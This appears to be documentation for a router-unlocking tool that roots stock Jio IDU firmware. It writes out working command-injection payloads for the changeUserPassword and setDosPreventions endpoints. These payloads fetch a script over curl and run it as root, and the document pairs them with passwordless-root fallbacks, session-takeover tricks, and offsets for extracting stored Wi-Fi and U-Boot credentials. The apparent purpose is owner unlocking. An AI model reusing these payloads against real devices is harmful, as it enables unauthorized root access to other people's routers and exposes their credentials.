# Stock Firmware Unlock and Internals

`jioidu stock` enables persistent root SSH on stock JIDU6xxx firmware over the local network without opening the chassis, using either live `/WCGI` command-injection routes or offline configuration-backup patching (`breeze`).

## `/WCGI` Authentication Quirks

All live stock interactions communicate with `POST https://192.168.31.1/WCGI` (`preLogin` -> `login` -> `postLogin` -> `logout`).

### Invalid `sysauth` Cookie Path

On login, stock firmware returns a composite token `<bearer>-<session>` in JSON alongside a `Set-Cookie` header shaped as:

```text
Set-Cookie: sysauth=<session>; path=https://192.168.31.1
```

Because `path=https://<host>` is not a valid RFC 6265 path prefix, standard HTTP clients discard `sysauth`. Subsequent `/WCGI` calls sent with `Authorization: Bearer <bearer>` alone then fail with `ERR_UNAUTHORIZED_OR_EXPIRED`. `internal/wcgi` parses `sysauth` with a regex, splits `token` on `-`, and re-inserts `sysauth` into the cookie jar with `Path: "/"`.

### Duplicate Admin Session Takeover

Stock firmware enforces a single active admin session. When a stale session exists, `login` responds with `ERR_LOGIN_DUPLICATE_ADMIN`.

- If `results.loggedId` and `results.token` are returned, `wcgi.Api.Connect` takes over the existing session via `postLogin` (`loggedId`, `authHeader`) — essential on Qualcomm `6j11` units where stale admin slots never expire and logging out of the browser fails to clear them.
- If `loggedId` is omitted, `Connect` polls every 10 seconds until `--patience` expires (default `900s`).

### Factory-Reset Lockout and Rate Limits

- **`ERR_POSTLOGIN_FACTORY_RESET`**: A factory-fresh or reset router accepts `login` but keeps the rest of `/WCGI` locked until the initial setup wizard finishes in the browser (`https://192.168.31.1`) and sets an admin password.
- **Credential lockout**: Roughly 5 consecutive `ERR_LOGIN_CREDENTIALS_FAIL` responses trigger a temporary login lockout. Verify the password (or `JIDU_ADMIN_PASS` / factory default `Jiocentrum` on `detect`/`check`) rather than retrying in a loop.
- **Target account**: Payloads target the guest account (`userType=2`, queried via `getUsers`), leaving the admin password untouched and preventing the API from tearing down the active admin session.

## Firmware Compatibility and Runtime Probe

`jioidu stock check` (`--json` supported) inspects `getFirmwareDetails` (`firmwareVersion`) against `sources.json` `compatibility` rules and probes `getDosPreventions` read-only:

| Family | Firmware Window | `changeUserPassword` | `setDosPreventions` | `jioidu stock check` Exit Code |
| :--- | :--- | :--- | :--- | :--- |
| MediaTek (`6j01`, `6101`) | `<= R2.0.18.x` | Closed (predates history) | Live if present | `0` if DoS live, `2` if closed (`breeze`/UART needed) |
| MediaTek (`6j01`, `6101`) | `R2.0.19.0`–`R2.0.19.5` | Transitional (`TEST`) | Live if present | `0` (`unlock` runs live history probe) |
| MediaTek (`6j01`, `6101`) | `R2.0.19.6`–`R3.2.0` | Confirmed open | Live if present | `0` |
| MediaTek (`6j01`, `6101`) | `R3.2.1`–`R3.2.2` | Transitional (`TEST`) | Live if present | `0` (`unlock` runs live history probe) |
| MediaTek (`6j01`, `6101`) | `>= R3.2.3` | Closed (`luci.sys.user.setpasswd`) | Live if `getDosPreventions` returns `OK` | `0` if DoS live, `2` if absent |
| Qualcomm (`6j11`) | `<= R3.2.6` | Confirmed open (probe still verifies) | Live if present | `0` |
| Qualcomm (`6j11`) | `>= R3.2.7` | Unconfirmed (`TEST`) | Live if present | `0` (`unlock` runs live history probe) |

## Route 1: `changeUserPassword`

### Lua History-Hash Shell-Out

On vulnerable stock builds (`usr/lib/lua/luci/model/jio/rules/user.lua` and `constants.lua`), `checkPasswordHistory` and `savePasswdHistory` construct an HMAC-SHA256 shell command using **double quotes**:

```lua
CMD_OPENSSL_HASH_PASSWORD = 'echo -n "%s" | openssl dgst -sha256 -mac HMAC -macopt key:%s | cut -d " " -f 2'
```

`luci.sys.exec` executes this via `/bin/sh` as `root`, evaluating any `$(...)` command substitution before `openssl` runs. By contrast, `setPassword` single-quotes the password passed to `passwd` and does not execute substitutions.

### Validator Rules and Payload Budget

Stock LuCI validation (`rules/common/vlib.lua`, `rules/user.lua`) enforces:

- **Length 8–32 characters** (`isStringValidLength`).
- **Character filter** (`hasValidChars1`, `^[^`\"'\|;%s]*$`): blocks literal spaces, quotes, backticks, `;`, and `|`, while permitting `$`, `(`, `)`, `{`, `}`.

Because spaces and pipes are rejected, `jioidu` encodes spaces as `${IFS}` and stages a callback script at `/a` (falling back to `a` if needed) in two calls:

```sh
<3-char-salt>$(curl${IFS}<LAN_IP>>/a)   # max 32 chars -> caps LAN IPv4 at 13 chars (e.g. 192.168.31.51)
<3-char-salt>$(sh${IFS}/a)               # 16 chars
```

If a salt + IPv4 payload exceeds 32 chars, `Injector.Encode` shrinks the salt prefix from 3 characters to 2; if it still exceeds 32 chars, it fails cleanly with an explicit budget error. Randomized prefixes (`RandomSalt`) prevent collisions with the router's 3-entry password history.

### False `OK` on `R2.0.18.2` vs `R3.2.3` Fix

- **Early builds (`R2.0.18.2`)**: Lack `checkPasswordHistory` and `savePasswdHistory`. `changeUserPassword` calls `passwd` literally, sets the literal string on guest, and returns `status: OK` without ever invoking `/bin/sh` — producing "payload accepted, no callback".
- **Fixed builds (`R3.2.3`, inspected on `JIDU6701`)**: Replaced `os.execute` with `luci.sys.user.setpasswd(username, password)`.
- **Live probe in `unlock`**: Before sending payloads, `wcgi.Unlock` sets the guest (`userType=2`) password to a random literal (`Salt!...`) and reads back `passwdHistory`. If `passwdHistory` does not advance, the password vector aborts (`ErrUnsupportedFirmware`) unless `--force` is passed, and execution proceeds to `setDosPreventions` if available.

### Direct SSH Fallback

If port `80` callback never hits `CallbackServer` (e.g., strict host firewall), `tryDirectUnlock` sends two inline `changeUserPassword` payloads (`passwd -d root` and `dropbear -R -p 22`), waits for passwordless root SSH, and installs `/etc/init.d/idu-ssh` and `--key` over SSH directly.

## Route 2: `setDosPreventions`

### `icmpControl` Interpolation

On `R3.x` builds where `changeUserPassword` is patched, `setDosPreventions` concatenates the `icmpControl` parameter unvalidated into an `iptables` command twice (for `--limit` and `--limit-burst`). There is no length cap or character filter. `wcgi.DosPayload` wraps the callback command as:

```text
1 -j RETURN; curl -s <LAN_IP>>/a; sh /a ; #
```

`1 -j RETURN` satisfies the first `--limit` argument, the semicolon executes the callback downloader once, and the trailing `#` comments out the second `icmpControl` interpolation.

### Best-Effort Settings Restore

Before sending the payload, `Unlock` snapshots `synPacketStatus`/`synPackets`, `udpConnectionStatus`/`udpConnection`, `icmpPingStatus`/`icmpPing`, and `icmpControlStatus`/`icmpControl` from `getDosPreventions`, then restores them in a `defer` call after injection (which also removes the injected `iptables` rule). Restore is best-effort: if the restore call warns or fails, verify DoS prevention settings manually in the stock Web UI.

## Persistent Dropbear SSH

### `S99idu-ssh` Startup Ordering

The vendor `/etc/init.d/dropbear` disables SSH on Release firmware boots, and stock builds lack `/etc/init.d/rc.local`. Persistence requires an init script ordered after `S50dropbear`:

```sh
#!/bin/sh /etc/rc.common
START=99
STOP=01
start() { dropbear -R -p 0.0.0.0:22; }
stop()  { killall dropbear; }
reload() { start; }
```

`Unlock` writes `/etc/init.d/idu-ssh` and symlinks `/etc/rc.d/S99idu-ssh` and `/etc/rc.d/K01idu-ssh`.

### Dropbear `2020.81` RSA-Only Quirk

Stock builds ship Dropbear `2020.81`, which frequently rejects `ssh-ed25519` public keys. Generate and pass a 2048-bit RSA keypair:

```sh
ssh-keygen -t rsa -b 2048 -f ~/.ssh/idu_rsa
jioidu stock unlock --key ~/.ssh/idu_rsa
```

`ValidatePublicKey` accepts `.pub` paths directly or automatically resolves `<key>.pub`.

### Host Key Rotation and Root Password

- Because `idu-ssh` starts Dropbear with `-R`, host keys may regenerate on reboot. Clear stale client entries with `ssh-keygen -R 192.168.31.1`.
- Unlock executes `passwd -d root` so Dropbear accepts passwordless `none` authentication even when `--key` is installed. Once archival backup is finished (or before connecting the router to an untrusted network), run `passwd` over SSH or replace stock firmware with OpenWrt.

## Offline `breeze` Backup Route

### When to Use Breeze

Use `jioidu stock breeze` when `jioidu stock check` reports `NO` (older `R2.0.18.x` units predating password history or patched `R3.x` units without `setDosPreventions`) and the stock Web UI still exposes **Administration -> Management -> Backup Settings** and **Restore Settings**.

### Cryptographic Flow and Archive Hardening

Stock backups are gzipped tarballs encrypted with OpenSSL PBKDF2 AES-256 using `/etc/server.key`. `wcgi.Breeze` performs all edits locally offline:

1. Decrypts the downloaded backup via environment passphrase (`openssl enc -pbkdf2 -d -aes256 -pass env:JIOIDU_OPENSSL_KEY`, never exposing `/etc/server.key` in process arguments).
2. Extracts safely (`safeExtractTarGz` rejects `..` path traversal, absolute paths, writes through symlinks, and macOS `._*`/`.DS_Store` junk).
3. Sets a `$1$` MD5-crypt root password hash in `etc/shadow` (when `--root-password` >= 8 chars and optional `--salt` `[./0-9A-Za-z]{1,8}` are provided) and/or writes `--key` `.pub` into `etc/dropbear/authorized_keys` and `root/.ssh/authorized_keys` (`0600`).
4. Installs Dropbear startup hooks into `etc/rc.local` (inserted before `exit 0`), `etc/firewall.user` (only if referenced by `etc/config/firewall`), `etc/mwan3.user`, and `/etc/init.d/idu-ssh` + `S99idu-ssh` / `K01idu-ssh`.
5. Repacks every tar entry with `uid=0`, `gid=0` (`root:root`), re-encrypts via temp file with `/etc/server.key`, decrypt-verifies the temp output, and atomically installs `--out` (default `encrypted_backup_mod.tar.gz`, mode `0600`).

### `/sbin/jiodualwan.sh` Quirk

Legacy community scripts injected Dropbear solely into `etc/mwan3.user` and asked users to toggle **WAN -> Dual WAN** in the Web UI. On stock firmware, `/sbin/jiodualwan.sh` silently exits `1` and refuses to save Dual WAN unless running in `mod` mode, with EoGre disabled, and never on `JIDU6501`. `jioidu stock breeze` installs `etc/rc.local` (invoked by `/etc/init.d/done`), `etc/firewall.user`, and `S99idu-ssh` directly so SSH starts without relying on Dual WAN. If you ever toggle Dual WAN as a fallback, turn it back off once SSH is reachable.

### Executing and Restoring Breeze

```sh
# Recommended: embed RSA key so `jioidu backup --key` and `jioidu flash --key` work immediately
jioidu stock breeze ~/Downloads/stock_backup.tar.gz --key ~/.ssh/idu_rsa --out encrypted_backup_mod.tar.gz

# Or set a root password (note: jioidu automated wrappers use key or passwordless auth, not root password)
jioidu stock breeze ~/Downloads/stock_backup.tar.gz --root-password 'YourRootPass99'
```

Upload `encrypted_backup_mod.tar.gz` under **Administration -> Management -> Restore Settings**, wait for reboot, then verify `ssh -i ~/.ssh/idu_rsa root@192.168.31.1 'ls -l /etc/rc.d/S99idu-ssh'`. Recreate `S99idu-ssh` over SSH if an old stock restorer stripped symlinks.

## MTD, UBI, and MFG Layouts

### Environment Location vs Empty `mtd2`

- On MediaTek `6j01` / `6101`, the partition labeled `u-boot-env` (`/dev/mtd2`) is **empty**.
- The active U-Boot environment lives inside UBI volume `/dev/ubi0_0` inside `mtd5` (referenced by `/etc/fw_env.config`), with a secondary vendor config in `mtd8` (`/etc/jio.config`).
- U-Boot console login credentials (`uboot_user_name`, `uboot_user_password`) are **not** stored in U-Boot env; they live in `/dev/mtd7` (`MFG`).

### Vendor MFG Encodings

`internal/mfg` decodes `partitions/mtd7_MFG.bin` across five vendor formats into `credentials.env` and `uboot_credentials.env`:

| ODM / Model | Detection & Layout | MAC Offset / Key |
| :--- | :--- | :--- |
| **Alpha** | `"Alpha"` signature at `0x06`; fixed offsets (`0x10` `sn`, `0x1F` `WiFi-SSID`, `0x37` `WiFi-Password`, `0x6E` `hardware_version`, `0x85` `device_model`, `0x91` `ascii_mac`, `0xA2` `wanmode`, `0xB4` `hw_id`) | Binary MAC at `0x00..0x06` (`JIDU6201` uses `0x00`) |
| **Sercomm** (`SRCMJIO_`: `JIDU6401`, `JIDU6611`) | `"mfg.data"` ASCII or UTF-16LE (`0xff 0xfe`) header; up to 128 32-byte slots starting at `0x40` (`JIDU\d{4}`, `RS...` serial, `AirFiber`/`Jio` SSID + adjacent PSK) | `JIDU6401` fallback binary MAC at `0x20..0x26` |
| **JIDU6601** | Structured header / fallback model scan | ASCII MAC string scan at offset `0x1d0` |
| **Skyworth** (`SKYWJIO_`: `JIDU6701`) | Plaintext `KEY=VALUE` records (`WiFi-SSID=`, `device_model=`, `uboot_user_name=`, `uboot_user_password=`) | `mac=` key |
| **Telpa** | Serial match `R[ST][A-Z0-9]{13}` followed by 15-byte `WiFi-SSID` and 16-byte `WiFi-Password` | Fallback scan / `credentials.env` |
